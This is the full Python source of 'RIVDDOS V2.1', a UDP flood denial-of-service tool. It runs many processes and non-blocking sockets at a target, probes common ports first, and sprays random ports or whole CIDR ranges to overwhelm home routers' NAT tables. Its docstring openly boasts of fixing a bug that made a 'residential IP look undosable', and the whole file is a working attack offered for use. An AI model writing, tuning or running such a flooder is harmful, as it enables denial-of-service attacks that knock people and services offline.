#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RIVDDOS V2.1  --  UDP BRUTALIZER, SECOND BLOOD
==============================================
Pure stdlib. No pystyle, no pip, nothing to install.

What V1 (the original Brutalize) got wrong:
  * ONE shared socket for all threads -> the kernel serialises it, threads
    fight each other, throughput plateaus early.
  * Blocking sendto() -> a full socket buffer parks the thread on a syscall
    the scheduler has to wake up again.
  * random.randint() called per packet -> Python-level cost inside the hot loop.
  * Inflated "Mb/s" display (bytes x8 every 50 ms) that never touches the
    real syscall result.
  * No error accounting at all: `except: pass` swallowed everything, so a
    dead run looked identical to a healthy one.

What V2 did instead:
  * N worker PROCESSES (no GIL) x N non-blocking sockets each = real
    parallelism, kernel receives from many descriptors at once.
  * Large SO_SNDBUF per socket.
  * Payload ring pre-built once per worker, zero allocation in the loop.
  * Port ring pre-built once, zero randint() in the loop.
  * Honest counters: ok / would-block drops / refused / errors, split apart.
  * Peak and health verdict, so a stall is visible in the first second.

What V2.1 fixes on top of that:
  * WINDOWS UDP RESET BUG (the reason a residential IP looked undosable).
    An ICMP port-unreachable comes back as WSAECONNRESET (10054) on Windows,
    Python raises ConnectionResetError, and V2 only caught
    ConnectionRefusedError -> the socket was closed and reopened on every
    single packet. Now SIO_UDP_CONNRESET is cleared on the socket, and both
    reset and refused errors are counted without ever tearing the socket down.
  * PORT PREFLIGHT. Before flooding, ~21 common ports are probed over TCP.
    A home router shows "everything closed" instead of silently doing nothing.
  * ALL-PORTS FALLBACK. If nothing is open, all-ports UDP is chosen
    automatically: the router has to translate each unique destination port,
    which is exactly where a residential CPE stalls.
  * ANY ADDRESS FORM: hostname, IPv4, IPv6, host:port and CIDR (a CIDR hands
    out a different address per packet, i.e. more NAT entries).
  * Per-socket address cursor with a prime stride, so two workers never walk
    the same ring in lockstep.

Usage:
    python rivddos_v2.py
    python rivddos_v2.py --ip 1.2.3.4 --port 80 --time 30
    python rivddos_v2.py -y --ip example.com --port 443
    python rivddos_v2.py --probe-only --ip 1.2.3.4
    python rivddos_v2.py -y                 # all maximum defaults, instant

Press Enter on every prompt for maximum settings.
"""

import argparse
import array
import ctypes
import ipaddress
import math
import multiprocessing as mp
import os
import random
import socket
import sys
import threading
import time

# ── palette ──────────────────────────────────────────────────────────────────
ESC = "\033["
RESET = ESC + "0m"
BOLD = ESC + "1m"
DIM = ESC + "2m"

BLUE = (60, 140, 255)
PURPLE = (185, 90, 255)
DEEP = (40, 60, 160)
ICE = (150, 220, 255)
WARN = (255, 190, 70)
BAD = (255, 90, 110)
GOOD = (110, 240, 190)


def fg(rgb):
    return f"{ESC}38;2;{rgb[0]};{rgb[1]};{rgb[2]}m"


WHITE = fg((235, 240, 255))
DARK = fg((110, 120, 165))
ACC = fg(PURPLE)
ACC2 = fg(BLUE)
OKC = fg(GOOD)
ERRC = fg(BAD)
WARNC = fg(WARN)


def mix(a, b, t):
    return (
        int(a[0] + (b[0] - a[0]) * t),
        int(a[1] + (b[1] - a[1]) * t),
        int(a[2] + (b[2] - a[2]) * t),
    )


def gradient(text, a=BLUE, b=PURPLE):
    """Blue -> purple ramp over the visible characters."""
    out = []
    vis = [c for c in text if c != " "]
    n = max(len(vis), 1)
    k = 0
    for c in text:
        if c == " ":
            out.append(c)
            continue
        out.append(fg(mix(a, b, k / n)) + c)
        k += 1
    return "".join(out) + RESET


def vt_on():
    if os.name == "nt":
        try:
            k = ctypes.windll.kernel32
            h = k.GetStdHandle(-11)
            mode = ctypes.c_uint32()
            if k.GetConsoleMode(h, ctypes.byref(mode)):
                k.SetConsoleMode(h, mode.value | 0x0004)
        except Exception:
            pass
    try:
        sys.stdout.reconfigure(encoding="utf-8")
    except Exception:
        pass


def title(s):
    if os.name == "nt":
        try:
            ctypes.windll.kernel32.SetConsoleTitleW(s)
            return
        except Exception:
            pass
    try:
        sys.stdout.write(f"{ESC}]0;{s}\a")
    except Exception:
        pass


# ── ASCII ────────────────────────────────────────────────────────────────────
LOGO = r"""
    ██████╗ ██╗██╗   ██╗██████╗ ██████╗  ██████╗ ███████╗
    ██╔══██╗██║██║   ██║██╔══██╗██╔══██╗██╔═══██╗██╔════╝
    ██████╔╝██║██║   ██║██║  ██║██║  ██║██║   ██║███████╗
    ██╔══██╗██║╚██╗ ██╔╝██║  ██║██║  ██║██║   ██║╚════██║
    ██║  ██║██║ ╚████╔╝ ██████╔╝██████╔╝╚██████╔╝███████║
    ╚═╝  ╚═╝╚═╝  ╚═══╝  ╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝
"""


def banner():
    os.system("cls" if os.name == "nt" else "clear")
    title("RIVDDOS V2.1 — UDP BRUTALIZER")
    print()
    for line in LOGO.strip("\n").splitlines():
        print("  " + gradient(line, ICE, PURPLE))
    print()
    print("  " + gradient(" ".join("▰" for _ in range(46)), BLUE, PURPLE))
    print("  " + fg(DEEP) + BOLD + "UDP BRUTALIZER  ·  V2.1  ·  SECOND BLOOD" + RESET)
    print(
        "  "
        + DARK
        + f"python {sys.version_info.major}.{sys.version_info.minor}"
        + f"  ·  {mp.cpu_count()} cores  ·  stdlib only"
        + RESET
    )
    print("  " + gradient(" ".join("▰" for _ in range(46)), PURPLE, BLUE))
    print()


def row(label, value, color=WHITE):
    print(f"   {DARK}{label:<22}{RESET}{color}{value}{RESET}")


def bar(frac, width=34):
    frac = 0.0 if frac < 0 else (1.0 if frac > 1 else frac)
    fill = int(frac * width)
    body = "█" * fill
    return gradient(body, ICE, PURPLE) + DARK + "░" * (width - fill) + RESET


def human(n):
    if n >= 1_000_000_000:
        return f"{n / 1_000_000_000:.2f}G"
    if n >= 1_000_000:
        return f"{n / 1_000_000:.2f}M"
    if n >= 1_000:
        return f"{n / 1_000:.1f}k"
    return str(n)


def gb(n):
    return f"{n / 1_000_000_000:.2f}"


# ── address parsing ──────────────────────────────────────────────────────────
# Common service ports, used only for the preflight probe.
COMMON_PORTS = [
    (21, "ftp"), (22, "ssh"), (23, "telnet"), (25, "smtp"), (53, "dns"),
    (80, "http"), (110, "pop3"), (143, "imap"), (443, "https"), (445, "smb"),
    (587, "smtp"), (993, "imaps"), (995, "pop3s"), (3306, "mysql"),
    (3389, "rdp"), (5432, "postgres"), (6379, "redis"), (8080, "http-alt"),
    (8443, "https-alt"), (25565, "minecraft"), (27015, "srcds"),
]

CIDR_CAP = 512          # addresses kept out of a CIDR


class TargetError(Exception):
    pass


def _resolve(host, family):
    """Hostname -> list of addresses. Raises TargetError with a clear reason."""
    try:
        info = socket.getaddrinfo(host, 0, family, socket.SOCK_DGRAM)
    except socket.gaierror as e:
        if family == socket.AF_INET6:
            raise TargetError(f"no IPv6 address for {host}") from e
        raise TargetError(f"cannot resolve {host}") from e
    out = []
    for item in info:
        a = item[4][0]
        if a not in out:
            out.append(a)
    if not out:
        raise TargetError(f"no address for {host}")
    return out


def parse_target(raw, default_port=None):
    """
    Accepts: IPv4, IPv6, hostname, host:port, [v6]:port, v4/cidr, v6/cidr.
    Returns dict(family, ips, port, cidr, shown, total).
    """
    s = (raw or "").strip()
    if not s:
        raise TargetError("empty target")

    port = default_port
    host = s

    # [v6]:port  /  v4:port  /  host:port
    if s.startswith("["):
        end = s.find("]")
        if end < 0:
            raise TargetError("unclosed [ ] in target")
        host = s[1:end]
        rest = s[end + 1:]
        if rest.startswith(":"):
            tail = rest[1:]
            if not tail.isdigit():
                raise TargetError("port after : is not a number")
            port = int(tail)
        elif rest:
            raise TargetError("garbage after ]")
    elif s.count(":") == 1:
        h, _, tail = s.partition(":")
        if tail.isdigit():
            host, port = h, int(tail)
        elif tail:
            raise TargetError("port after : is not a number")

    if port is not None and not (1 <= port <= 65535):
        raise TargetError("port must be 1-65535")

    # CIDR / range
    if "/" in host:
        try:
            net = ipaddress.ip_network(host, strict=False)
        except ValueError as e:
            raise TargetError(f"bad network {host}") from e
        hosts = list(net.hosts()) or [net.network_address]
        family = socket.AF_INET6 if net.version == 6 else socket.AF_INET
        ips = [str(h) for h in hosts[:CIDR_CAP]]
        return {"family": family, "ips": ips, "port": port,
                "cidr": True, "shown": len(ips), "total": len(hosts)}

    # literal address?
    try:
        addr = ipaddress.ip_address(host)
    except ValueError:
        addr = None

    if addr is not None:
        family = socket.AF_INET6 if addr.version == 6 else socket.AF_INET
        return {"family": family, "ips": [str(addr)], "port": port,
                "cidr": False, "shown": 1, "total": 1}

    # hostname
    family = socket.AF_UNSPEC
    if os.environ.get("RIVDDOS_IPV6") == "1":
        family = socket.AF_INET6
    ips = _resolve(host, family)
    if family == socket.AF_UNSPEC and len(ips) > 1:
        # keep the family of the first answer, one address is enough
        first = ips[0]
        v6 = ":" in first
        ips = [a for a in ips if (":" in a) == v6]
    return {"family": socket.AF_INET6 if ":" in ips[0] else socket.AF_INET,
            "ips": ips, "port": port, "cidr": False,
            "shown": len(ips), "total": len(ips)}


# ── preflight probe ──────────────────────────────────────────────────────────
def probe(ip, family, timeout=0.35, ports=None):
    """TCP connect scan of the common ports. Returns {port: bool}."""
    ports = ports or [p for p, _ in COMMON_PORTS]
    result = {p: False for p in ports}
    lock = threading.Lock()

    def one(p):
        try:
            s = socket.socket(family, socket.SOCK_STREAM)
            s.settimeout(timeout)
            try:
                rc = s.connect_ex((ip, p))
            finally:
                s.close()
            with lock:
                result[p] = (rc == 0)
        except OSError:
            pass

    threads = [threading.Thread(target=one, args=(p,), daemon=True) for p in ports]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout + 0.6)
    return result


def probe_ports(extra=None):
    """The probe list, with the user's own port forced in when it is unusual."""
    ports = [p for p, _ in COMMON_PORTS]
    if extra and extra not in ports:
        ports.append(extra)
    return ports


def show_probe(ip, res, extra=None):
    names = dict(COMMON_PORTS)
    if extra:
        names[extra] = "target"
    openp = [p for p, ok in res.items() if ok]
    cells = []
    for p in sorted(res):
        nm = names.get(p, "?")
        if res.get(p):
            cells.append(f"{OKC}{p}{RESET}{DARK}/{nm}{RESET}")
        else:
            cells.append(f"{DARK}{p}/{nm}{RESET}")
    print(f"   {DARK}probe {ip} · {len(openp)} open / {len(res)} checked{RESET}")
    line = "   "
    for c in cells:
        if len(line) + 22 > 100:
            print(line)
            line = "   "
        line += c + "  "
    if line.strip():
        print(line)
    return openp


# ── packet ring ──────────────────────────────────────────────────────────────
STRIDE = 7919


def build_port_ring(n, low=1, high=65535):
    """Pre-shuffled port ring, so the hot loop never calls randint()."""
    a = array.array("H", range(low, high + 1))
    random.shuffle(a)
    ring = array.array("H", (a[i % len(a)] for i in range(n)))
    return ring


# ── engine ───────────────────────────────────────────────────────────────────
SNDBUF = 4 * 1024 * 1024
BLOBS = 32
FLUSH = 2048
NADDR = 8192            # size of the pre-built (ip, port) address ring
NO_RESET = getattr(socket, "SIO_UDP_CONNRESET", None)
# Errors that mean "the address is not reachable", not "the socket is dead".
# Rebuilding the socket for these is pure churn.
UNREACH = {
    getattr(os, "ENETUNREACH", 101),
    getattr(os, "EHOSTUNREACH", 113),
    getattr(os, "ENETDOWN", 100),
    getattr(os, "EADDRNOTAVAIL", 99),
}


def _new_sock(family):
    s = socket.socket(family, socket.SOCK_DGRAM)
    s.setblocking(False)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SNDBUF)
    except OSError:
        pass
    if NO_RESET is not None:
        # Windows: stop ICMP port-unreachable surfacing as WSAECONNRESET.
        try:
            s.ioctl(NO_RESET, False)
        except (OSError, AttributeError, ValueError):
            pass
    return s


def worker(family, ips, port, size, nsocks, counter, drops, refused, errs, stop,
           unreach, ring=None):
    connected = (len(ips) == 1 and port is not None)

    payloads = [os.urandom(size) for _ in range(BLOBS)]
    nblob = len(payloads)

    # Pre-built destination ring: one tuple per entry, no allocation in the loop.
    if connected:
        addrs = None
        naddr = 0
    else:
        if port is not None:
            ports = array.array("H", (port,))
        elif ring is None:
            ports = build_port_ring(1000 if family == socket.AF_INET6 else 16384)
        else:
            ports = ring
        addrs = [(ips[k % len(ips)], ports[k % len(ports)])
                 for k in range(min(NADDR, len(ips) * len(ports)))]
        naddr = len(addrs)

    pool = []
    for _ in range(nsocks):
        try:
            s = _new_sock(family)
            if connected:
                s.connect((ips[0], port))
            pool.append(s)
        except OSError:
            break
    if not pool:
        return

    n = len(pool)
    # Per-socket cursor, offset and drifting by a prime stride. The stride is
    # folded into the ring length so one subtraction always wraps it.
    stride = ((STRIDE % naddr) or 1) if naddr else 1
    curs = [(i * (naddr // max(n, 1))) % max(naddr, 1) for i in range(n)]
    si = 0
    bi = 0
    ok = block = ref = err = unr = 0

    while not stop.is_set():
        s = pool[si]
        blob = payloads[bi]
        bi += 1
        if bi >= nblob:
            bi = 0

        try:
            if connected:
                s.send(blob)
            else:
                pi = curs[si]
                s.sendto(blob, addrs[pi])
                curs[si] = pi + stride
                if curs[si] >= naddr:
                    curs[si] -= naddr
            ok += 1
        except BlockingIOError:
            block += 1
        except (ConnectionRefusedError, ConnectionResetError):
            # Port closed / ICMP unreachable. The socket is still fine — this
            # is exactly the case V2 got wrong and then churned on.
            ref += 1
        except OSError as e:
            if e.errno in UNREACH:
                unr += 1
            else:
                err += 1
                try:
                    s.close()
                except OSError:
                    pass
                try:
                    ns = _new_sock(family)
                    if connected:
                        ns.connect((ips[0], port))
                    pool[si] = ns
                except OSError:
                    pool[si] = s
        si += 1
        if si >= n:
            si = 0

        if ok + block + ref + err >= FLUSH:
            with counter.get_lock():
                counter.value += ok
                drops.value += block
                refused.value += ref
                errs.value += err
            ok = block = ref = err = unr = 0

    with counter.get_lock():
        counter.value += ok
        drops.value += block
        refused.value += ref
        errs.value += err


# ── monitor ──────────────────────────────────────────────────────────────────
def verdict(block, err, pps, peak, port_closed, unr=0):
    if pps == 0:
        if unr:
            return "unreachable — no route to this address", ERRC
        if port_closed:
            return "silent — port closed, nothing answers", ERRC
        return "silent — nothing leaving the NIC", ERRC
    if port_closed and pps > 0:
        return "sending, but the port is closed — use all-ports", WARNC
    if peak and pps < peak * 0.20:
        return "collapsing — buffer or uplink saturated", WARNC
    if (block + err) > pps * 0.25:
        return "saturated — kernel refuses, this is the ceiling", WARNC
    if pps < 1_000:
        return "running low — try more sockets", WARNC
    return "healthy — packets are leaving", OKC


def monitor(size, counter, drops, refused, errs, unreach, stop, seconds,
            port_closed):
    t0 = time.monotonic()
    last = t0
    prev = 0
    peak = 0
    peak_mbps = 0.0
    total_bytes = 0
    total_ok = 0

    while not stop.is_set():
        time.sleep(0.25)
        now = time.monotonic()
        if now - last < 1.0:
            continue
        dt = now - last
        last = now
        cur = counter.value
        pps = int((cur - prev) / dt)
        prev = cur
        block = drops.value
        err = errs.value
        unr = unreach.value
        ref = refused.value
        if pps > peak:
            peak = pps
        total_ok = cur
        total_bytes = cur * size
        el = now - t0

        if seconds and el >= seconds:
            stop.set()
            break

        mbps = pps * size * 8 / 1_000_000
        if mbps > peak_mbps:
            peak_mbps = mbps
        v, vc = verdict(block, err, pps, peak, port_closed, unr)
        cap = max(peak, 1)
        line = (
            f"\r  {ACC}{mbps:7.2f}{RESET} {DARK}Mb/s{RESET} {bar(pps / cap)} "
            f"{ACC2}{human(pps)}{RESET} {DARK}pps sent{RESET}\n"
            f"  {DARK}{int(el)//3600:02d}:{int(el)//60%60:02d}:{int(el)%60:02d}{RESET}"
            f" {DARK}·{RESET} total {ACC}{gb(total_bytes)}{RESET} {DARK}Gb{RESET}"
            f" {DARK}· peak {human(peak)}{RESET}"
            f" {DARK}· drop {human(block)}{RESET}"
            f" {DARK}· ref {human(ref)}{RESET}"
            f" {DARK}· err {human(err)}{RESET}  {vc}● {v}{RESET}"
            f"\x1b[K"
        )
        sys.stdout.write(line)
        sys.stdout.flush()
        sys.stdout.write("\x1b[2A")
        sys.stdout.flush()

    print("\x1b[2B")
    return total_ok, total_bytes, peak, peak_mbps


# ── main ─────────────────────────────────────────────────────────────────────
def run(cfg):
    tgt = cfg["target"]
    ips, port, size = tgt["ips"], tgt["port"], cfg["size"]
    procs, socks = cfg["procs"], cfg["socks"]

    banner()

    shown = ips[0] if len(ips) == 1 else f"{ips[0]} … {ips[-1]}"
    label = shown + ("" if port is None else f":{port}")
    print(f"  {fg(DEEP)}{BOLD}TARGET{RESET}")
    row("address", label, ACC2)
    if tgt["cidr"]:
        row("network", f"{tgt['shown']} of {tgt['total']} hosts", WARNC)
    row("family", "IPv6" if tgt["family"] == socket.AF_INET6 else "IPv4", WHITE)
    row("port", "ALL PORTS (random)" if port is None else str(port), WHITE)
    row("payload", f"{size} bytes", WHITE)
    row("processes", str(procs), WHITE)
    row("sockets / proc", str(socks), WHITE)
    row("total sockets", str(procs * socks), WHITE)
    row("kernel sndbuf", f"{SNDBUF // 1024} KiB per socket", WHITE)
    if cfg.get("probe_line"):
        row("probe", cfg["probe_line"][0], cfg["probe_line"][1])
    print()

    ctx = mp.get_context("spawn")
    counter = ctx.Value(ctypes.c_longlong, 0)
    drops = ctx.Value(ctypes.c_longlong, 0)
    refused = ctx.Value(ctypes.c_longlong, 0)
    errs = ctx.Value(ctypes.c_longlong, 0)
    unreach = ctx.Value(ctypes.c_longlong, 0)
    stop = ctx.Event()
    ring = None
    if port is None:
        ring = build_port_ring(1000 if tgt["family"] == socket.AF_INET6 else 16384)

    procs_list = []
    t0 = time.monotonic()
    for _ in range(procs):
        p = ctx.Process(
            target=worker,
            args=(tgt["family"], ips, port, size, socks,
                  counter, drops, refused, errs, stop, unreach, ring),
            daemon=True,
        )
        p.start()
        procs_list.append(p)

    print(f"   {OKC}▶{RESET} {DARK}{procs} processes x {socks} sockets —"
          f" Ctrl+C to stop{RESET}\n")

    port_closed = bool(cfg.get("closed"))
    try:
        total, nbytes, peak, peak_mbps = monitor(
            size, counter, drops, refused, errs, unreach, stop,
            cfg["time"], port_closed
        )
    except KeyboardInterrupt:
        stop.set()
        print()
        total = counter.value
        nbytes = total * size
        peak = peak_mbps = 0

    stop.set()
    for p in procs_list:
        p.join(timeout=1.5)
        if p.is_alive():
            p.terminate()
    el = max(time.monotonic() - t0, 0.001)

    print()
    print("  " + gradient(" ".join("▰" for _ in range(46)), PURPLE, BLUE))
    print(f"  {fg(DEEP)}{BOLD}RUN REPORT{RESET}")
    print("  " + gradient(" ".join("▰" for _ in range(46)), BLUE, PURPLE))
    row("duration", f"{el:.1f}s", WHITE)
    row("target", label, ACC2)
    row("packets sent", f"{total:,}", WHITE)
    row("data", f"{gb(nbytes)} Gb", ACC)
    row("average pps", f"{int(total / el):,}", WHITE)
    row("average Mb/s", f"{nbytes * 8 / 1_000_000 / el:.2f}", WHITE)
    if peak:
        row("peak pps", f"{peak:,}", OKC)
        row("peak Mb/s", f"{peak_mbps:.2f}", OKC)
    row("would-block drops", f"{drops.value:,}", WARNC)
    row("refused (icmp)", f"{refused.value:,}", WARNC)
    row("unreachable", f"{unreach.value:,}", WARNC)
    row("socket errors", f"{errs.value:,}", ERRC)
    print("  " + gradient(" ".join("▰" for _ in range(46)), PURPLE, BLUE))
    print()
    if port_closed:
        print(f"  {WARNC}!{RESET} {DARK}the probed port was closed — packets are"
              f" going out, but the router answers nothing.{RESET}")
        print(f"  {DARK}for such targets leave the port empty: all-ports mode"
              f" forces one NAT translation per packet.{RESET}\n")
    print(
        f"  {DARK}pps counts send() calls the kernel accepted, not confirmed"
        f" arrivals. drops = full socket buffer, i.e. this is the ceiling.{RESET}\n"
    )


# ── prompts ──────────────────────────────────────────────────────────────────
def ask(label, default, cast=int, hint=""):
    try:
        raw = input(
            f"   {ACC2}▸{RESET} {WHITE}{label}{RESET}"
            + (f" {DARK}[{hint}]{RESET}" if hint else "")
            + f" {ACC}> {RESET}"
        ).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        return default
    if raw == "":
        return default
    try:
        return cast(raw)
    except (ValueError, TypeError):
        print(f"   {WARNC}!{RESET} {DARK}not valid, using {default}{RESET}")
        return default


def ask_ip(default=None):
    while True:
        try:
            raw = input(
                f"   {ACC2}▸{RESET} {WHITE}Target{RESET}"
                f" {DARK}[ip · host · ip:port · cidr]{RESET} {ACC}> {RESET}"
            ).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return default or sys.exit(0)
        if not raw and default:
            return default
        try:
            t = parse_target(raw)
            return raw
        except TargetError as e:
            print(f"   {WARNC}!{RESET} {DARK}{e}{RESET}")


def ask_port(default):
    """Empty = all ports. Anything else must be a real port number."""
    while True:
        try:
            raw = input(
                f"   {ACC2}▸{RESET} {WHITE}Port{RESET} {DARK}[all 1-65535]{RESET}"
                f" {ACC}> {RESET}"
            ).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return default
        if raw == "":
            return default
        try:
            p = int(raw)
        except ValueError:
            print(f"   {WARNC}!{RESET} {DARK}not a number{RESET}")
            continue
        if 1 <= p <= 65535:
            return p
        print(f"   {WARNC}!{RESET} {DARK}port must be 1-65535{RESET}")


def interactive():
    banner()
    print(f"  {DARK}Enter = maximum. Nothing here is capped low.{RESET}\n")
    raw = ask_ip()
    tgt = parse_target(raw)
    banner()
    row("resolved", f"{tgt['ips'][0]}"
        + ("" if len(tgt["ips"]) == 1 else f" (+{len(tgt['ips']) - 1})"), ACC2)
    print()

    port = ask_port(tgt["port"])
    tgt["port"] = port

    closed = False
    openp = []
    if tgt["family"] == socket.AF_INET and not tgt.get("cidr"):
        print(f"   {DARK}preflight…{RESET}")
        res = probe(tgt["ips"][0], tgt["family"], ports=probe_ports(port))
        openp = show_probe(tgt["ips"][0], res, port)
        if port is not None:
            closed = port not in openp
        if not openp and port is None:
            print(f"   {WARNC}!{RESET} {DARK}nothing open — all-ports UDP is the"
                  f" right vector here, keeping it{RESET}")
        print()

    size = ask("Bytes per packet", 1472, int, "1472 = 1500 MTU")
    size = max(16, min(size, 65507))
    cores = mp.cpu_count()
    procs = ask("Processes", cores, int, f"{cores}")
    procs = max(1, min(procs, cores * 4))
    socks = ask("Sockets per process", 24, int, "24")
    socks = max(1, min(socks, 64))
    secs = ask("Seconds (0 = until Ctrl+C)", 0, int, "0")
    print()
    probe_line = None
    if "openp" in dir():
        probe_line = (f"{len(openp)} open of {len(COMMON_PORTS)}", WARNC if not openp else OKC)
    return {"target": tgt, "size": size, "procs": procs, "socks": socks,
            "time": secs, "closed": closed, "probe_line": probe_line}


def main():
    vt_on()
    ap = argparse.ArgumentParser(add_help=True)
    ap.add_argument("--ip", "--target", dest="ip")
    ap.add_argument("--port", type=int)
    ap.add_argument("--size", type=int, default=1472)
    ap.add_argument("--procs", type=int, default=mp.cpu_count())
    ap.add_argument("--socks", type=int, default=24)
    ap.add_argument("--time", type=int, default=0)
    ap.add_argument("--probe-only", action="store_true")
    ap.add_argument("--no-probe", action="store_true")
    ap.add_argument("--ipv6", action="store_true", help="prefer IPv6 on hostnames")
    ap.add_argument("-y", "--yes", action="store_true")
    a = ap.parse_args()

    if a.ipv6:
        os.environ["RIVDDOS_IPV6"] = "1"

    cores = mp.cpu_count()
    if a.yes and not a.ip:
        banner()
        a.ip = input(f"   {ACC2}▸{RESET} Target {ACC}> {RESET}").strip()

    if not a.ip:
        run(interactive())
        return

    banner()
    try:
        tgt = parse_target(a.ip, a.port)
    except TargetError as e:
        print(f"   {ERRC}!{RESET} {WHITE}{e}{RESET}")
        print(f"   {DARK}accepts: 1.2.3.4 · example.com · 1.2.3.4:80 · "
              f"::1 · [::1]:80 · 10.0.0.0/24{RESET}\n")
        return

    if a.probe_only:
        row("target", tgt["ips"][0], ACC2)
        openp = show_probe(
            tgt["ips"][0],
            probe(tgt["ips"][0], tgt["family"], ports=probe_ports(tgt["port"])),
            tgt["port"],
        )
        print(f"\n   {DARK}{len(openp)} open of {len(COMMON_PORTS)} checked{RESET}\n")
        return

    cfg = {
        "target": tgt,
        "size": max(16, min(a.size, 65507)),
        "procs": max(1, min(a.procs, cores * 4)),
        "socks": max(1, min(a.socks, 64)),
        "time": a.time,
        "closed": False,
        "probe_line": None,
    }

    if not a.no_probe and tgt["family"] == socket.AF_INET and not tgt["cidr"]:
        openp = show_probe(
            tgt["ips"][0],
            probe(tgt["ips"][0], tgt["family"], ports=probe_ports(tgt["port"])),
            tgt["port"],
        )
        if tgt["port"] is not None and tgt["port"] not in openp:
            cfg["closed"] = True
        if not openp and tgt["port"] is None:
            print(f"   {WARNC}!{RESET} {DARK}nothing open — all-ports UDP it is{RESET}")
        cfg["probe_line"] = (f"{len(openp)} open of {len(COMMON_PORTS)}",
                             WARNC if not openp else OKC)

    run(cfg)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n  {DARK}aborted{RESET}\n")
